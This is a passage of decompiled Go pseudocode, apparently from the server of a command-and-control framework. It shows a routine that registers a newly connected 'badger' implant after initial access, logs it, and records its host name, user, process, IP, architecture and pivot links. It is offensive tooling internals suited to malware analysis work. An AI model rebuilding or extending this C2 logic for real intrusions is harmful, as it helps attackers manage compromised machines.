  void **v130; // r11
  _QWORD *v131; // rax
  __int64 v132; // rdx
  void **v133; // r11
  _QWORD *v134; // rax
  __int64 v135; // rdx
  void **v136; // r11
  _QWORD *v137; // rax
  __int64 v138; // rdx
  void **v139; // r11
  _QWORD *v140; // rax
  __int64 v141; // rdx
  void **v142; // r11
  _QWORD *v143; // rax
  __int64 v144; // rdx
  void **v145; // r11
  _QWORD *v146; // rax
  void *v147; // rcx
  _QWORD *v148; // rax
  __int64 v149; // rdx
  void **v150; // r11
  _QWORD *v151; // rax
  __int64 v152; // rdx
  void **v153; // r11
  _QWORD *v154; // rax
  __int64 v155; // rdx
  void **v156; // r11
  _QWORD *v157; // rax
  void *v158; // rsi
  _QWORD *v159; // rax
  __int64 v160; // rcx
  void **v161; // r11
  __int64 v162; // rbx
  _QWORD *v163; // rax
  void *v164; // rdx
  _QWORD *v165; // rax
  void *v166; // rsi
  _QWORD *v167; // rax
  void *v168; // rcx
  _QWORD *v169; // rax
  __int64 v170; // rdx
  void **v171; // r11
  _QWORD *v172; // rax
  __int64 v173; // rcx
  void **v174; // r11
  void *v175; // rcx
  void **v176; // r11
  __int64 v177; // rax
  RTYPE *v178; // rdx
  __int64 v179; // r8
  __int64 v180; // rbx
  bool v181; // zf
  __int64 v182; // rax
  char v183; // r8
  __int64 v184; // rax
  RTYPE *v185; // rdx
  uint8 **v186; // rdi
  uint8 *v187; // r8
  __int64 v188; // rdi
  __int64 v189; // rbx
  bool v190; // zf
  uint8 *v191; // rcx
  void **v192; // r11
  uint8 *v193; // rdx
  void *v194; // rbx
  void **v195; // r11
  unsigned __int64 v196; // rbx
  char v197; // bl
  __int64 v198; // rax
  __int64 v199; // rbx
  __int64 v200; // rax
  __int64 v201; // rbx
  char v202; // [rsp+56h] [rbp-402h]
  char v203; // [rsp+57h] [rbp-401h]
  __int64 v204; // [rsp+60h] [rbp-3F8h]
  __int64 v205; // [rsp+68h] [rbp-3F0h]
  __int64 v206; // [rsp+70h] [rbp-3E8h]
  __int64 v207; // [rsp+78h] [rbp-3E0h]
  __int64 v208; // [rsp+88h] [rbp-3D0h]
  __int64 v209; // [rsp+90h] [rbp-3C8h] BYREF
  __int64 v210; // [rsp+98h] [rbp-3C0h]
  __int64 v211; // [rsp+A0h] [rbp-3B8h]
  __int64 v212; // [rsp+A8h] [rbp-3B0h]
  __int64 v213; // [rsp+B0h] [rbp-3A8h]
  __int64 v214; // [rsp+B8h] [rbp-3A0h]
  __int64 v215; // [rsp+C0h] [rbp-398h]
  __int64 v216; // [rsp+C8h] [rbp-390h]
  __int64 v217; // [rsp+D0h] [rbp-388h]
  __int64 v218; // [rsp+D8h] [rbp-380h]
  __int64 v219; // [rsp+E0h] [rbp-378h]
  __int64 v220; // [rsp+E8h] [rbp-370h]
  RTYPE *v221; // [rsp+F0h] [rbp-368h]
  RTYPE *v222; // [rsp+F8h] [rbp-360h]
  signed __int64 v223; // [rsp+100h] [rbp-358h]
  unsigned __int64 v224; // [rsp+108h] [rbp-350h]
  char v225[32]; // [rsp+110h] [rbp-348h] BYREF
  char v226[32]; // [rsp+130h] [rbp-328h] BYREF
  char v227[32]; // [rsp+150h] [rbp-308h] BYREF
  char v228[32]; // [rsp+170h] [rbp-2E8h] BYREF
  uint8 *v229; // [rsp+190h] [rbp-2C8h]
  uint8 *v230; // [rsp+198h] [rbp-2C0h]
  __int64 v231; // [rsp+1A0h] [rbp-2B8h]
  void *v232; // [rsp+1A8h] [rbp-2B0h]
  __int64 v233; // [rsp+1B0h] [rbp-2A8h]
  char *v234; // [rsp+1B8h] [rbp-2A0h]
  __int64 v235; // [rsp+1C0h] [rbp-298h]
  __int64 v236; // [rsp+1C8h] [rbp-290h]
  __int64 v237; // [rsp+1D0h] [rbp-288h]
  __int64 v238; // [rsp+1D8h] [rbp-280h]
  __int64 v239; // [rsp+1E0h] [rbp-278h]
  __int64 v240; // [rsp+1E8h] [rbp-270h]
  __int64 v241; // [rsp+1F0h] [rbp-268h]
  char *v242; // [rsp+1F8h] [rbp-260h]
  __int64 v243; // [rsp+200h] [rbp-258h]
  __int64 v244; // [rsp+208h] [rbp-250h]
  __int64 v245; // [rsp+210h] [rbp-248h]
  __int64 v246; // [rsp+218h] [rbp-240h]
  __int64 v247; // [rsp+220h] [rbp-238h]
  __int64 v248; // [rsp+228h] [rbp-230h]
  __int64 v249; // [rsp+230h] [rbp-228h]
  void *v250; // [rsp+238h] [rbp-220h]
  uint8 *v251; // [rsp+240h] [rbp-218h]
  __int64 v252; // [rsp+248h] [rbp-210h]
  __int64 v253; // [rsp+250h] [rbp-208h]
  uint8 *v254; // [rsp+258h] [rbp-200h]
  __int64 *v255; // [rsp+260h] [rbp-1F8h]
  __int64 v256; // [rsp+268h] [rbp-1F0h]
  __int64 v257; // [rsp+270h] [rbp-1E8h]
  char *v258; // [rsp+278h] [rbp-1E0h]
  __int64 v259; // [rsp+280h] [rbp-1D8h]
  __int128 v260; // [rsp+288h] [rbp-1D0h] BYREF
  time.Time v261; // [rsp+298h] [rbp-1C0h]
  string v262; // [rsp+2B0h] [rbp-1A8h] BYREF
  __int64 v263; // [rsp+2C0h] [rbp-198h]
  __int64 v264; // [rsp+2C8h] [rbp-190h]
  void *v265; // [rsp+2D0h] [rbp-188h]
  __int64 v266; // [rsp+2D8h] [rbp-180h]
  void *v267; // [rsp+2E0h] [rbp-178h]
  __int64 v268; // [rsp+2E8h] [rbp-170h]
  __int64 v269; // [rsp+2F0h] [rbp-168h]
  __int64 v270; // [rsp+2F8h] [rbp-160h]
  void *v271; // [rsp+300h] [rbp-158h]
  __int64 v272; // [rsp+308h] [rbp-150h]
  __int64 v273; // [rsp+310h] [rbp-148h]
  __int64 v274; // [rsp+318h] [rbp-140h]
  void *v275; // [rsp+320h] [rbp-138h]
  __int64 v276; // [rsp+328h] [rbp-130h]
  void *v277; // [rsp+330h] [rbp-128h]
  __int64 v278; // [rsp+338h] [rbp-120h]
  _2__QWORDs v279; // [rsp+340h] [rbp-118h]
  void *v280; // [rsp+350h] [rbp-108h]
  __int64 v281; // [rsp+358h] [rbp-100h]
  _QWORD v282[31]; // [rsp+360h] [rbp-F8h] BYREF
  unsigned __int8 v283; // [rsp+500h] [rbp+A8h]
  unsigned __int8 v284; // [rsp+500h] [rbp+A8h]
  char *v285; // [rsp+508h] [rbp+B0h]
  char *v286; // [rsp+508h] [rbp+B0h]
  unsigned __int64 v287; // [rsp+510h] [rbp+B8h]
  unsigned __int64 v288; // [rsp+510h] [rbp+B8h]
  __int64 v289; // [rsp+518h] [rbp+C0h]
  __int64 v290; // [rsp+518h] [rbp+C0h]
  __int64 v291; // [rsp+520h] [rbp+C8h]
  __int64 v292; // [rsp+520h] [rbp+C8h]
  __int64 v293; // [rsp+528h] [rbp+D0h]
  __int64 v294; // [rsp+528h] [rbp+D0h]
  __int64 v295; // [rsp+530h] [rbp+D8h]
  __int64 v296; // [rsp+530h] [rbp+D8h]
  _QWORD *v297; // [rsp+538h] [rbp+E0h]
  _QWORD *v298; // [rsp+538h] [rbp+E0h]
  __int64 v299; // [rsp+540h] [rbp+E8h]
  `struct { F uintptr; .autotmp_110 string }` *v300; // 0:rax.8
  `struct { F uintptr; .autotmp_111 string }` *v301; // 0:rax.8
  $24FCF9A71E54C5FE5D6BA030F8F166FC *v302; // 0:rax.8
  $DD30D6ED1BE08B4D49BB3DA17B4AC0CC *v303; // 0:rax.8
  _2__DWORDs v304; // 0:kr58_8.8
  string v305; // 0:rdi.16
  _2__QWORDs v306; // 0:kr80_16.16
  _2__QWORDs v307; // 0:kr90_16.16
  _2__QWORDs v308; // 0:krA0_16.16
  __QWORD__BYTE v309; // 0:krB0_16.16
  _2__QWORDs v310; // 0:kr100_16.16
  _2__QWORDs v311; // 0:kr110_16.16
  _2__QWORDs v312; // 0:kr120_16.16
  _2__QWORDs v313; // 0:kr130_16.16
  string v314; // 0:kr160_16.16
  _2__QWORDs v315; // 0:kr170_16.16
  _2__QWORDs v316; // 0:kr1E0_16.16
  _3__QWORDs v317; // 0:kr40_24.24
  _3__QWORDs v318; // 0:krC0_24.24
  _3__QWORDs v319; // 0:krE8_24.24
  time.Time v320; // 0:kr140_24.24
  _3__QWORDs v321; // 0:kr180_24.24
  _3__QWORDs v322; // 0:kr1A8_24.24
  _3__QWORDs v323; // 0:kr1C0_24.24
  _4__QWORDs v324; // 0:kr00_32.32
  time.Time v325; // 0:rax.8,8:rbx.8,16:rcx.8
  _7__QWORDs result; // 0:rax.8,8:rbx.8,16:rcx.8,24:rdi.32

  while ( (unsigned __int64)&v209 <= *(_QWORD *)(v29 + 16) )
  {
    v284 = a1;
    v286 = a2;
    v288 = a3;
    v290 = a4;
    v292 = a5;
    v294 = a6;
    v296 = a7;
    v298 = a8;
    v299 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v284;
    a2 = v286;
    a3 = v288;
    a4 = v290;
    a5 = v292;
    a6 = v294;
    a7 = v296;
    a8 = v298;
    a9 = v299;
  }
  v295 = a7;
  v293 = a6;
  v241 = a16;
  v213 = a17;
  v244 = a18;
  v216 = a19;
  v243 = a20;
  v215 = a21;
  v249 = a23;
  v220 = a24;
  v247 = a25;
  v219 = a26;
  v240 = a27;
  v212 = a28;
  v30 = &unk_84C120;
  if ( a22 == 0 )
    v30 = &unk_84C11D;
  v250 = v30;
  if ( a29 != 0 )
  {
    if ( a29 == 1 )
    {
      v31 = 3;
      v32 = (char *)&unk_84C105;
    }
    else
    {
      v31 = 0;
      if ( a29 == 2 )
        v31 = 3;
      v33 = nullptr;
      if ( a29 == 2 )
        v33 = (char *)&unk_84C108;
      v32 = v33;
    }
  }
  else
  {
    v31 = 4;
    v32 = "full";
  }
  v283 = a1;
  v297 = a8;
  v242 = v32;
  v214 = v31;
  v291 = a5;
  v289 = a4;
  v218 = a13;
  v246 = a12;
  v287 = a3;
  v285 = a2;
  v259 = a9;
  if ( a15 != 0 )
  {
    v217 = a15;
    v245 = a14;
    v324 = `encoding/base64.(*Encoding).DecodeString`(qword_B59300, a14, a15);
    if ( v324._3 != 0 )
    {
      v40 = v217;
      v41 = v245;
    }
    else
    {
      v237 = v324._0;
      if ( main.DecodeUTF16(v324._0, v324._1, v324._2)._2 != 0 )
      {
        v224 = v324._1 >> 1;
        v210 = (v324._1 >> 1) + 1LL;
        v35 = runtime.makeslice(&RTYPE_uint8, v210, v210);
        v36 = v210;
        v37 = v237;
        v38 = 0;
        v39 = 0;
        while ( v324._1 > v38 )
        {
          if ( v324._1 <= (unsigned __int64)v38 )
            runtime.panicIndex(v38, v38, v324._1);
          if ( v39 >= v36 )
            runtime.panicIndex(v39, v38, v36);
          *(_BYTE *)(v35 + v39) = *(_BYTE *)(v37 + v38);
          v38 += 2;
          ++v39;
        }
        if ( v224 > v36 )
          runtime.panicSliceAcap(v35, v38, v224);
        v196 = v224;
      }
      else
      {
        v317 = runtime.stringtoslicebyte(v228);
        v35 = v317._0;
        v196 = v317._1;
      }
      v316 = runtime.slicebytetostring(0, v35, v196);
      v41 = v316._0;
      v40 = v316._1;
    }
    a9 = v259;
    v34 = v40;
    v245 = v41;
  }
  else
  {
    v245 = 0;
    v34 = 0;
  }
  v217 = v34;
  if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, a9, &unk_84C13E, 3)._1 != 0 )
  {
    v44 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v259, &unk_84C13E, 3);
    if ( (RTYPE *)*v44 != &RTYPE_string )
      runtime.panicdottypeE(*v44, &RTYPE_string, &`RTYPE_interface {}`);
    v45 = (__int64 *)v44[1];
    v43 = *v45;
    v42 = v45[1];
  }
  else
  {
    v42 = 0;
    v43 = 0;
  }
  v208 = v42;
  v235 = v43;
  if ( v42 == 0 )
    goto LABEL_35;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
  {
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v42 = v208;
    v43 = v235;
  }
  v197 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v43, v42)._1;
  v46 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v46 != 0 )
  {
    v203 = v197;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v46);
    v197 = v203;
  }
  if ( v197 != 0 )
  {
LABEL_35:
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v304 = strconv.FormatInt(qword_B89908, 10);
    LODWORD(v198) = v304._0;
    LODWORD(v199) = v304._1;
    v307 = runtime.concatstring2(0, &unk_84C005, 2, v198, v199);
    v200 = v307._0;
    v201 = v307._1;
    v229 = (uint8 *)v307._0;
    v57 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v57 != 0 )
    {
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v57);
      v200 = (__int64)v229;
      v201 = v307._1;
    }
    if ( v283 != 0 )
    {
      v308 = runtime.concatstring2(0, v285, v287, v200, v201);
      v234 = (char *)v308._0;
      v318 = strings.genSplit(v308._0, v308._1, "-<>-", 4, 0, -1);
      if ( (__int64)v318._1 <= 1 )
      {
        v81 = 0;
        v80 = 0;
      }
      else
      {
        v79 = 16 * (v318._1 - 2LL);
        v80 = *(_QWORD *)(v318._0 + v79);
        v81 = *(_QWORD *)(v318._0 + v79 + 8);
      }
      v209 = v81;
      v236 = v80;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v309 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]map[string]interface {}`, qword_B59180, v297[2], v297[3]);
      v82 = *(_QWORD *)v309._0;
      v83 = *(_QWORD *)(v309._0 + 8LL);
      v84 = *(_QWORD *)(v309._0 + 16LL);
      v85 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      v86 = 0;
      if ( v309._1 != 0 )
        v86 = v84;
      v87 = 0;
      if ( v309._1 != 0 )
        v87 = v83;
      v88 = 0;
      if ( v309._1 != 0 )
        v88 = v82;
      if ( (_DWORD)v85 != 0 )
      {
        v233 = v88;
        v207 = v86;
        v206 = v87;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v85);
        v88 = v233;
        v87 = v206;
        v86 = v207;
      }
      v319 = main.parsePivotGraph((__int64)v229, v307._1, v236, v209, v88, v87, v86);
      v232 = (void *)v319._0;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v89 = (void **)runtime.mapassign_faststr(
                       &`RTYPE_map[string][]map[string]interface {}`,
                       qword_B59180,
                       v297[2],
                       v297[3]);
      v89[1] = (void *)v319._1;
      v89[2] = (void *)v319._2;
      if ( dword_B89DB0 != 0 )
      {
        v91 = runtime.gcWriteBarrier2();
        v90 = v232;
        *v91 = v232;
        v91[1] = *v89;
      }
      else
      {
        v90 = v232;
      }
      *v89 = v90;
      v92 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v92 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v92);
      v73 = v208;
      v74 = v208 == 0;
      v75 = v308._1;
      v76 = v234;
      v77 = v209;
      v78 = v236;
    }
    else
    {
      v58 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
      if ( (_DWORD)v58 != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v257 = runtime.makemap_small(v58);
      v256 = runtime.convTstring(v229, v307._1);
      v59 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v257, "name", 4);
      *v59 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v61 = runtime.gcWriteBarrier2();
        v60 = v256;
        *v61 = (void *)v256;
        v61[1] = (void *)v59[1];
      }
      else
      {
        v60 = v256;
      }
      v59[1] = v60;
      v62 = (__int64 *)runtime.mapassign_faststr(
                         &`RTYPE_map[string][]map[string]interface {}`,
                         qword_B59180,
                         v297[2],
                         v297[3]);
      v63 = v62[1] + 1;
      v64 = *v62;
      if ( v62[2] < v63 )
      {
        v255 = v62;
        v65 = runtime.growslice(1, &`RTYPE_map[string]interface {}`);
        v66 = v255;
        v255[2] = v67;
        if ( dword_B89DB0 != 0 )
        {
          v68 = runtime.gcWriteBarrier2();
          *v68 = (void *)v65;
          v68[1] = (void *)*v66;
        }
        *v66 = v65;
        v69 = v65;
        v62 = v66;
        v64 = v69;
      }
      v62[1] = v63;
      if ( dword_B89DB0 != 0 )
      {
        v71 = runtime.gcWriteBarrier2();
        v70 = v257;
        *v71 = (void *)v257;
        v71[1] = *(void **)(v64 + 8 * v63 - 8);
      }
      else
      {
        v70 = v257;
      }
      *(_QWORD *)(v64 + 8 * v63 - 8) = v70;
      v72 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v72 != 0 )
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v72);
      v73 = v208;
      v74 = v208 == 0;
      v75 = v287;
      v76 = v285;
      v77 = 0;
      v78 = 0;
    }
    v224 = v75;
    v258 = v76;
    v209 = v77;
    v236 = v78;
    if ( v74 )
    {
      v93 = (__int64)v229;
      v94 = v307._1;
    }
    else
    {
      v310 = runtime.concatstring3(0, v229, v307._1, "-<>-", 4, v235, v73);
      v93 = v310._0;
      v94 = v310._1;
    }
    v204 = v94;
    v229 = (uint8 *)v93;
    v95 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
    if ( (_DWORD)v95 != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    ++qword_B89908;
    v96 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( v96 != 0 )
      v95 = `sync.(*Mutex).unlockSlow`(&stru_B898E8, v96);
    v97 = main.GenNonce(v95);
    if ( v98 < 8 )
      runtime.panicSliceAlen(v97, v98, 8);
    v248 = v97;
    v311 = runtime.concatstring3(0, v229, v204, &unk_84BFF3, 2, v97, 8);
    v238 = v311._0;
    v211 = v311._1;
    v262 = sBadgerAuthenti;
    v263 = v289;
    v264 = v291;
    v265 = &unk_90F030;
    v266 = 1;
    v267 = &unk_90F038;
    v268 = 1;
    v269 = v246;
    v270 = v218;
    v271 = &unk_910A90;
    v272 = 1;
    v273 = v241;
    v274 = v213;
    v275 = &unk_90F030;
    v276 = 1;
    v277 = &unk_90F038;
    v278 = 1;
    v279 = v311;
    v280 = &unk_90F030;
    v281 = 1;
    v312 = runtime.concatstrings(v227, &v262, 11, 11);
    main.badger_logger(v312._0, v312._1, v229, v204, 1);
    v282[0] = "[Initial Access] ";
    v282[1] = 17;
    v282[2] = v238;
    v282[3] = v211;
    v282[4] = &unk_84BFCF;
    v282[5] = 2;
    v282[6] = v246;
    v282[7] = v218;
    v282[8] = &unk_910A90;
    v282[9] = 1;
    v282[10] = v241;
    v282[11] = v213;
    v282[12] = ") from ";
    v282[13] = 7;
    v282[14] = v289;
    v282[15] = v291;
    v282[16] = &unk_84C007;
    v282[17] = 2;
    v282[18] = v244;
    v282[19] = v216;
    v282[20] = &unk_84C009;
    v282[21] = 2;
    v282[22] = v243;
    v282[23] = v215;
    v282[24] = &unk_84C141;
    v282[25] = 3;
    v282[26] = v293;
    v282[27] = v295;
    v282[28] = &unk_90F030;
    v282[29] = 1;
    v313 = runtime.concatstrings(0, v282, 15, 15);
    v223 = v313._1;
    v254 = (uint8 *)v313._0;
    v301 = (`struct { F uintptr; .autotmp_111 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_111 string }`);
    v301->.F = (uintptr)main.process_badger_authentication.func2;
    v301->.autotmp_111.len = v223;
    v99 = v224;
    v100 = v224 == 0;
    if ( v224 == 0 )
      v99 = 6;
    v224 = v99;
    v101 = v258;
    if ( v100 )
      v101 = "Direct";
    v258 = v101;
    if ( dword_B89DB0 != 0 )
    {
      v103 = runtime.gcWriteBarrier1();
      v102 = v254;
      *v103 = v254;
    }
    else
    {
      v102 = v254;
    }
    v301->.autotmp_111.str = v102;
    runtime.newproc(v301);
    v239 = runtime.makemap(&`RTYPE_map[string]interface {}`, 19, 0);
    v256 = runtime.convTstring(v248, 8);
    v104 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_cookie", 8);
    *v104 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v106 = runtime.gcWriteBarrier2();
      v105 = v256;
      *v106 = (void *)v256;
      v106[1] = (void *)v104[1];
    }
    else
    {
      v105 = v256;
    }
    v104[1] = v105;
    v320 = (time.Time)time.Now(v104);
    v261 = v320;
    if ( (v320.wall & 0x8000000000000000LL) != 0LL )
    {
      v261.ext = ((2 * v320.wall) >> 31) + 0xDD7B17F80LL;
      v261.wall = v261.wall & 0x3FFFFFFF;
    }
    v261.loc = nullptr;
    v325.wall = v261.wall;
    v325.ext = v261.ext;
    v325.loc = nullptr;
    v305.str = (uint8 *)"01-02-2006 15:04:05";
    v305.len = 19;
    v314 = time.Time.Format(v325, v305);
    v256 = runtime.convTstring(v314.str, v314.len);
    v107 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_seen", 6);
    *v107 = &RTYPE_string;
    v254 = (uint8 *)&unk_B2D6C0 + 8 * v283;
    if ( dword_B89DB0 != 0 )
    {
      v109 = runtime.gcWriteBarrier2();
      v108 = v256;
      *v109 = (void *)v256;
      v109[1] = (void *)v107[1];
    }
    else
    {
      v108 = v256;
    }
    v107[1] = v108;
    v256 = runtime.convTstring(*v297, v297[1]);
    v110 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_c2", 4);
    *v110 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v112 = runtime.gcWriteBarrier2();
      v111 = v256;
      *v112 = (void *)v256;
      v112[1] = (void *)v110[1];
    }
    else
    {
      v111 = v256;
    }
    v110[1] = v111;
    v256 = runtime.convTstring(v297[2], v297[3]);
    v113 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_c2_id", 7);
    *v113 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v115 = runtime.gcWriteBarrier2();
      v114 = v256;
      *v115 = (void *)v256;
      v115[1] = (void *)v113[1];
    }
    else
    {
      v114 = v256;
    }
    v113[1] = v114;
    v256 = runtime.convTstring(v246, v218);
    v116 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_h_name", 8);
    *v116 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v118 = runtime.gcWriteBarrier2();
      v117 = v256;
      *v118 = (void *)v256;
      v118[1] = (void *)v116[1];
    }
    else
    {
      v117 = v256;
    }
    v116[1] = v117;
    v256 = runtime.convTstring(v245, v217);
    v119 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_p_name", 8);
    *v119 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v121 = runtime.gcWriteBarrier2();
      v120 = v256;
      *v121 = (void *)v256;
      v121[1] = (void *)v119[1];
    }
    else
    {
      v120 = v256;
    }
    v119[1] = v120;
    v256 = runtime.convTstring(v241, v213);
    v122 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_uid", 5);
    *v122 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v124 = runtime.gcWriteBarrier2();
      v123 = v256;
      *v124 = (void *)v256;
      v124[1] = (void *)v122[1];
    }
    else
    {
      v123 = v256;
    }
    v122[1] = v123;
    v256 = runtime.convTstring(v244, v216);
    v125 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_pid", 5);
    *v125 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v127 = runtime.gcWriteBarrier2();
      v126 = v256;
      *v127 = (void *)v256;
      v127[1] = (void *)v125[1];
    }
    else
    {
      v126 = v256;
    }
    v125[1] = v126;
    v256 = runtime.convTstring(v243, v215);
    v128 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_tid", 5);
    *v128 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v130 = runtime.gcWriteBarrier2();
      v129 = v256;
      *v130 = (void *)v256;
      v130[1] = (void *)v128[1];
    }
    else
    {
      v129 = v256;
    }
    v128[1] = v129;
    v256 = runtime.convTstring(v240, v212);
    v131 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_wver", 6);
    *v131 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v133 = runtime.gcWriteBarrier2();
      v132 = v256;
      *v133 = (void *)v256;
      v133[1] = (void *)v131[1];
    }
    else
    {
      v132 = v256;
    }
    v131[1] = v132;
    v256 = runtime.convTstring(v247, v219);
    v134 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_ip", 4);
    *v134 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v136 = runtime.gcWriteBarrier2();
      v135 = v256;
      *v136 = (void *)v256;
      v136[1] = (void *)v134[1];
    }
    else
    {
      v135 = v256;
    }
    v134[1] = v135;
    v256 = runtime.convTstring(v249, v220);
    v137 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_bld", 5);
    *v137 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v139 = runtime.gcWriteBarrier2();
      v138 = v256;
      *v139 = (void *)v256;
      v139[1] = (void *)v137[1];
    }
    else
    {
      v138 = v256;
    }
    v137[1] = v138;
    v256 = runtime.convTstring(v289, v291);
    v140 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_l_ip", 6);
    *v140 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v142 = runtime.gcWriteBarrier2();
      v141 = v256;
      *v142 = (void *)v256;
      v142[1] = (void *)v140[1];
    }
    else
    {
      v141 = v256;
    }
    v140[1] = v141;
    v256 = runtime.convTstring(v242, v214);
    v143 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_type", 6);
    *v143 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v145 = runtime.gcWriteBarrier2();
      v144 = v256;
      *v145 = (void *)v256;
      v145[1] = (void *)v143[1];
    }
    else
    {
      v144 = v256;
    }
    v143[1] = v144;
    v146 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "is_pvt", 6);
    *v146 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v147 = (void *)v146[1];
      *runtime.gcWriteBarrier1() = v147;
    }
    v146[1] = v254;
    v256 = runtime.convTstring(v236, v209);
    v148 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "pvt_master", 10);
    *v148 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v150 = runtime.gcWriteBarrier2();
      v149 = v256;
      *v150 = (void *)v256;
      v150[1] = (void *)v148[1];
    }
    else
    {
      v149 = v256;
    }
    v148[1] = v149;
    v256 = runtime.convTstring(v258, v224);
    v151 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "pipeline", 8);
    *v151 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v153 = runtime.gcWriteBarrier2();
      v152 = v256;
      *v153 = (void *)v256;
      v153[1] = (void *)v151[1];
    }
    else
    {
      v152 = v256;
    }
    v151[1] = v152;
    v256 = runtime.convTstring(v250, 3);
    v154 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "b_arch", 6);
    *v154 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v156 = runtime.gcWriteBarrier2();
      v155 = v256;
      *v156 = (void *)v256;
      v156[1] = (void *)v154[1];
    }
    else
    {
      v155 = v256;
    }
    v154[1] = v155;
    v157 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v239, "dead", 4);
    *v157 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v158 = (void *)v157[1];
      *runtime.gcWriteBarrier1() = v158;
    }
    v157[1] = &unk_B2D6C0;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v159 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v229, v204);
    *v159 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v161 = runtime.gcWriteBarrier2();
      v160 = v239;
      *v161 = (void *)v239;
      v161[1] = (void *)v159[1];
    }
    else
    {
      v160 = v239;
    }
    v159[1] = v160;
    v162 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v162 != 0 )
      v159 = (_QWORD *)`sync.(*Mutex).unlockSlow`(&stru_B898E8, v162);
    v253 = runtime.makemap_small(v159);
    v163 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v253, "access", 6);
    *v163 = &RTYPE_bool;
